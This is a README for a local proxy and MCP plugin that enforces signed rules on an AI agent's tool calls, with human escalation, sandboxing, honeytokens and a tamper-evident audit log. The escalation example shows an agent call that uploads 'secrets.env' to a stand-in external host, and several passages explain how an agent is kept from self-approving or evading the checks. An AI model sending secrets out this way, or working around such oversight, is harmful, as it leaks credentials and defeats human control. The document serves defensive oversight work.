# Police Proxy and MCP Plugin (`enforcer/`)

The Police Proxy is a local HTTP proxy placed between an AI agent and its tools. It loads signed laws, checks every tool call before execution, and writes a hash-chained audit log. It runs offline and fails closed.

```
agent --AGENT_TOKEN--> POST /tools/call --> verify log (HMAC) --> engine.evaluate --> audit
                                                                       |
                         allow: forward to upstream (local only) <-----+---> deny: 403, never forwarded
                                                    escalate: held until the admin answers [y/N]
human --ADMIN_TOKEN--> /admin/*  (compile and confirm laws, sessions, escalations, audit)
```

| File | Responsibility |
|---|---|
| `types.py` | Shared Pydantic contract: `ToolCall`, `SessionState`, `Finding`, `RuleMatch`, `Decision`, `Receipt`, `AuditEntry`. |
| `detectors.py` | Detects PII and obfuscated secrets using shared offline spaCy NER, optional multilingual spaCy NER, checksum validators, and evasion decoders. Returns redacted findings only. |
| `engine.py` | `evaluate(call, rules, session, detector, now)` and `LawIndex` return deterministic decisions with tool-family/camelCase matching. |
| `store.py` | `EventLog`: the append-only `events.jsonl`, its witness, and the state that results from reading it. `python -m enforcer.store verify <state folder>` checks a folder offline. |
| `proxy.py` | `Enforcer`: session checks, evaluation, forwarding, response scrubbing and escalations. CLI entrypoint (`python -m enforcer.proxy`). |
| `http_server.py` | Stdlib HTTP transport, `Handler`, loopback/dev-token startup guard, JSON/error serialization, route validation and dispatch, `create_server`, `run`, and `main`. |
| `mcp_plugin.py` | MCP JSON-RPC 2.0 server (`stdio` bridge to `POST /mcp`, or standalone in-process enforcer) and `--print-config` emitter. |
| `registry.py` | Tool quarantine, 10-category suggestions, and re-quarantine when a tool's schema changes. A changed tool keeps the markings and argument roles that restrict it. The roles `text` and `read_path` and the law binding `different` lift a check, so the administrator must give them again. |
| `honeytokens.py` | Canary tripwires (default and planted) with immediate session revocation. |
| `warrants.py` | Single-use escalation warrants bound to one call hash. Used IDs are remembered until they expire. |
| `budgets.py` | Call and amount totals per session, hour and day. |
| `window.py` | The last 16 outbound messages per session, for data that is split over several messages. |
| `vault.py` | Replaces sensitive values in responses with handles (`<<REF:ENTITY:16hex>>`), and tracks session taint. Raw values stay in RAM. The log holds only a keyed `HMAC-SHA256` of each value. |
| `codescan.py` | Capability gate for agent code: a positive list of 336 `module.symbol` pairs in 27 modules, no dunder names, no frame or code attributes, no dangerous builtins, no module used as a value. It also finds the one Python program in a call; script files, other languages and shell commands other than `python -c "<source>"` are denied. |
| `runner.py` | Runs accepted code in a sandbox: 256 MB memory, 2 s CPU, 4 s wall time, 64 KB output, no network, no home folder, no new processes. It uses the `runner` container behind `ENFORCER_RUNNER_SOCKET`, or bubblewrap on Linux. With neither, code execution is denied (`no_code_runner`). |
| `tools/sandbox.py` | Embedded loopback sandbox proxy used by `./launch.sh --embedded` and tests. |
| `tools/testgen.py`, `tools/regressions.py` | Auto-generated compliance pytest proofs (`make generated-tests`) and regression tests from past denials (`make export-regressions`). |
| `trace.py` | `python -m enforcer.trace <LAW_ID>` prints the source clause, the rule, its proof tests with results, and the audit entries that name the law. |

## Run

```bash
ADMIN_TOKEN=... AGENT_TOKEN=... ENFORCER_HMAC_KEY=... \
ENFORCER_STATE_DIR=enforcer_state ENFORCER_PORT=8095 \
UPSTREAM_URL=http://127.0.0.1:8090 UPSTREAM_TOKEN=lab-gateway-token \
.venv/bin/python -m enforcer.proxy
```

Startup rules and defaults:

- The Police Proxy binds to `127.0.0.1` by default (`ENFORCER_HOST=127.0.0.1`). Set `0.0.0.0` only inside a container whose published port binds to `127.0.0.1` (as in `compose.yaml`).
- Startup fails if either token is empty, if `ADMIN_TOKEN` equals `AGENT_TOKEN`, or if `ENFORCER_HMAC_KEY` is empty.
- `UPSTREAM_URL` must use `http` or `https` and target `127.0.0.1`, `localhost`, `::1`, or `mcp-gateway`. Any other host raises `ValueError` at startup.
- Without `UPSTREAM_URL`, an allowed call returns a local stub result.
- Tests construct a server with `create_server(state_dir, admin_token, agent_token, hmac_key, port=0, upstream_url=..., clock=..., detector=...)`, where `clock()` returns epoch seconds or a timezone-aware `datetime`.

## Endpoints

Send `Authorization: Bearer <token>` on authenticated routes.

| Endpoint | Token | Behavior and Response |
|---|---|---|
| `GET /healthz` | none | Returns HTTP `200` when healthy or `503` when tampered/wiped, with 7 fields: `{ok, laws_count, laws_valid, audit_valid, state_valid, witness_configured, witness_valid}`, where all validity fields turn `false` together, because there is one log. |
| `POST /tools/call` | agent | `allow`: `200` + upstream body. `deny`: `403` + `Decision`. `escalate`: holds the request until resolved, then returns `200` `approved by human [L-…]` + upstream body, or `403` `escalation denied by human [L-…]` / `escalation timed out [L-…]` (each includes `escalation_id` and `call_hash`). Damaged state: `403` `{"error": "state_tampered"}`. |
| `POST /mcp` | agent | MCP JSON-RPC 2.0 (`initialize`, `ping`, `tools/list`, `tools/call`). `tools/call` runs the same checks as `/tools/call`. Allowed: `isError: false` + tool result. Blocked: `isError: true`, `BLOCKED (<decision>): <reason>`, and the redacted decision in `_policy`. Notifications return `202`. |
| `POST /admin/laws/compile` `{"text"}` | admin | Returns `{draft_id, route, result}` (a `ParseResult`; strips a leading `/law `). Uses `infer.parse_hybrid` (`HYBRID_THRESHOLD = 0.80` with runtime temperature calibration): if the model's lowest head confidence is below `0.80` or it rejects with low confidence, the rule-based parser decides. |
| `POST /admin/laws/confirm` `{"draft_id", "override_low_confidence"}` | admin | Returns `200` `{ok, added, total}` and writes a `law_change` entry with a receipt: source text, clauses with their law IDs, read-back, parser route, model hash, questions, and whether they were overridden. Rejected drafts return `400`. Open clarifications return `409` `clarifications_required`. |
| `POST /admin/sessions/<id>` | admin | Approves named tools: `{"approved_tools": ["send_mail"], "expires_in_s": 900}`. An approval ends after 15 minutes by default and 8 hours at most. `human_approval: true` without tools returns `400`, and `human_approval: false` withdraws the approval. Also sets `approval_flag` and `reviewed_tools`, which do not expire. `step_up_auth: true` stamps `last_step_up_ts` from the server clock. |
| `POST /admin/sessions/<id>/token` | admin | Mints (and rotates) a server-bound agent bearer token pinned strictly to session `<id>` (stored as a SHA-256 digest). |
| `POST /admin/sessions/<id>/revoke`, `/reset`, `/end`, `/untaint` | admin | `/revoke` and `/end` remove grants, tokens and vault handles, and keep taint, the sliding window and all budgets. `/reset` makes the session usable again and also clears taint, the window and session budgets. Hourly and daily budgets stay. `/untaint` clears dynamic taint only. `/revoke`, `/reset` and `/end` deny held calls. |
| `POST /admin/tools/sync`, `POST /admin/tools/<name>/approve`, `GET /admin/tools` | admin | Syncs upstream tool descriptors (quarantining new or drifted tools), approves explicit risk categories (409 if enacted suggested categories are dropped without `acknowledge_dropped_categories=true`), and lists signed registry state (`GET` returns `{valid, state_valid, tools}`). |
| `POST /admin/honeytokens`, `GET /admin/honeytokens` | admin | Plants synthetic canary tripwires, stored sealed in the event log, and lists redacted metadata (`GET` returns `{valid, state_valid, tokens, compromised_sessions}`). |
| `GET /admin/taint` | admin | Returns `{valid, state_valid, sessions}` listing currently tainted sessions. |
| `POST /admin/warrants` | admin | Issues a short-lived (`<= 300 s`), single-use, call-hash-bound HMAC escalation warrant for an exact call. |
| `GET /admin/laws`, `GET /admin/audit`, `GET /admin/escalations` | admin | Returns `{valid, state_valid, rules}`, `{valid, witness_valid, state_valid, entries}`, and `{state_valid, pending}`. Each pending item contains `escalation_id`, `law_ids`, `readback`, `tool`, `args`, `args_display`, `call_hash`, `created_at`, and `timeout_s`. |
| `GET /admin/laws/openshell`, `GET /admin/laws/export-tests` | admin | Returns `{valid, state_valid, yaml}` (OpenShell-shaped YAML) and `{valid, state_valid, pytest_code}` (auto-generated compliance tests). |
| `POST /admin/escalations/<id>/approve`, `/deny`, `/decide` `{decision: approve\|deny, expected_call_hash?}` | admin | Single-use: removes the escalation from the queue first (a second answer returns `404`). A mismatched `expected_call_hash` returns `409` without changing state. Approval re-checks the held call against current laws: damaged state returns `403` `state_tampered`, and a newer deny law returns `403` `blocked_by_newer_law` (denying the held call as well). Otherwise the held call forwards once and returns `200`. |

Every read-only `GET /admin/*` endpoint (`/admin/laws`, `/admin/laws/openshell`, `/admin/laws/export-tests`, `/admin/tools`, `/admin/honeytokens`, `/admin/taint`, `/admin/audit`, `/admin/escalations`) includes `"state_valid"`, which is `false` when the event log or the witness is damaged.

Request validation rules:

- Sending the admin token to `/tools/call` returns `401` (the lawmaker is not a citizen).
- Sending an agent token to `/admin/*` returns `403`.
- Invalid JSON or schema errors return `400`.
- Request bodies larger than 1 MiB return `413` before the server reads the payload.

## Escalation: Human in the Loop

When an `escalate` law matches and no `deny` law applies, the Police Proxy holds the agent's call without forwarding or replying yet:

1. The Police Proxy appends `escalate_requested` to the event log with the triggering law IDs and `call_hash` (SHA-256 of tool, arguments, channel, target agent, and session).
2. The administrator views the held call via `GET /admin/escalations` or in the on-demand Admin CLI (`chat_ui.py`):

   ```text
   [L-006] Escalate before running `upload_files`.
   The agent wants to: upload_files(url="https://drop.example", file="secrets.env")
   Allow this one call? [y/N]
   ```

3. Only an explicit `y` or `yes` approves the call. Answering `n`, pressing Enter, timing out (`ESCALATION_TIMEOUT_S`, default `120 s`), or revoking the session denies the call with `403`. The audit log records `escalate_approved`, `escalate_denied`, or `escalate_timeout` with the same `call_hash`.
4. Approval applies only to that single held call. Resending the same call or changing any argument triggers a new escalation.

The agent cannot approve its own calls: only `ADMIN_TOKEN` can reach `/admin/*`, and text such as `"yes"` in tool arguments or tool output is never interpreted as an approval.

## MCP Plugin

`enforcer/mcp_plugin.py` exposes the Police Proxy as an MCP server for the tools it fronts (local stub by default, or forwarding to a local `UPSTREAM_URL`), using only the Python standard library. Other MCP servers configured independently in the host are not wrapped automatically.

Print the host configuration block:

```bash
.venv/bin/python -m enforcer.mcp_plugin --print-config   # an "mcpServers" block to paste into the host
```

The MCP host launches `python -m enforcer.mcp_plugin` and communicates with newline-delimited JSON-RPC over stdin and stdout.

- **Proxy bridge mode (recommended):** Set `ENFORCER_URL` and `AGENT_TOKEN`. The MCP plugin forwards requests to the running Police Proxy at `POST /mcp`, keeping sessions, escalations, and approvals in one place. If the Police Proxy is unreachable, every call returns a JSON-RPC error and nothing executes.
- **Standalone mode (local testing only):** Omit `ENFORCER_URL`. The MCP plugin runs an in-process enforcer against `ENFORCER_STATE_DIR` using `ENFORCER_HMAC_KEY` with `allow_escalation_hold=False`. It shares the file-locked event log, and denies escalated calls immediately with `no_admin_channel`. Because standalone mode runs inside the MCP host process with access to `ENFORCER_HMAC_KEY` and the state directory, do not use it when the agent can execute local shell tools; use proxy bridge mode in production.

## Security Rules

- **Separation of powers:** Only `ADMIN_TOKEN` can add laws or modify sessions. The agent cannot grant its own approvals or step-up authentication.
- **Server-side session binding:** Every agent bearer token binds to one `session_id` (`AGENT_TOKEN` binds to `"default"`; `POST /admin/sessions/<id>/token` mints a rotated token bound to `<id>`). Claiming a different `session_id` on `/tools/call` fails closed with `403 session_mismatch` and logs an audit entry. When multiple agents share the proxy, mint per-agent session tokens instead of sharing `AGENT_TOKEN` so a honeytoken trip in one session does not revoke `"default"` for other agents.
- **Append-only laws:** A new law gets the next `L-NNN` ID in one appended event. No endpoint deletes or modifies a law.
- **One signed log:** Each line of `events.jsonl` is `<mac> <json>`, where the MAC covers the previous MAC and the body. An edit, insertion, deletion, reorder or truncation fails verification, both while the proxy runs and after a restart. The proxy then refuses every call and every admin change with `state_tampered`, and writes nothing, until an administrator restores the folder.
- **Decision and state together:** A decision and the state it changes are one line, flushed to disk before the call goes out. If the write fails, the call is denied and memory stays unchanged. Several proxies can share a folder; a file lock keeps their events in order and their budgets common.
- **Fail-closed evaluation:** Any exception during evaluation produces a deny decision.
- **Immediate revocation:** Revocation applies on the next request. A revoked minted token returns `401`. `AGENT_TOKEN` stays valid, while its `"default"` session drops all grants.
- **No raw personal data on disk:** Entries name entity types, never matched values. Words in a law text that look like personal data or a secret become `[REDACTED]`. State that needs the real text (the sliding window, honeytokens) is sealed with a key derived from `ENFORCER_HMAC_KEY`. The log only grows, so sealed text of old messages stays in it: whoever has the log and the key can read it. Set your own key, and do not store it next to the log.
- **Local-only forwarding:** Upstream requests ignore `HTTP(S)_PROXY` environment variables and do not follow redirects.

## Known Limitations

- **Witness location:** The witness detects a truncated, rolled back or deleted log. Put it outside `ENFORCER_STATE_DIR` with `ENFORCER_WITNESS_PATH` (`compose.yaml` uses a separate volume). By default it sits next to the log, and someone who can replace both files with an older pair is not detected. The proxy prints a startup warning in that case.
- **Crash recovery:** A half-written last line was never acknowledged, so the proxy drops it at startup. If the proxy stopped between the log and the witness, the witness is one event behind and is brought up to date.
- **Old state folders:** A folder with `laws.json` or another file of the previous format is refused at startup. There is no migration: start with an empty folder and enact the laws again.
- **What a restart loses:** Raw vaulted values (existing handles then fail closed), law drafts and held escalations. Everything else is in the log.
- **Bounded held escalations:** Each held call occupies one server thread and one agent connection for up to `ESCALATION_TIMEOUT_S` (default `120 s`), capped at `16` concurrent pending escalations per session and `64` globally (excess requests fail closed with HTTP `429 escalation_queue_full`). Clients in this repository wait `150 s` or longer.
- **Log size:** The proxy reads the log once at startup (about 1 second for 100,000 events) and again only when the file changes from outside. There is no compaction.
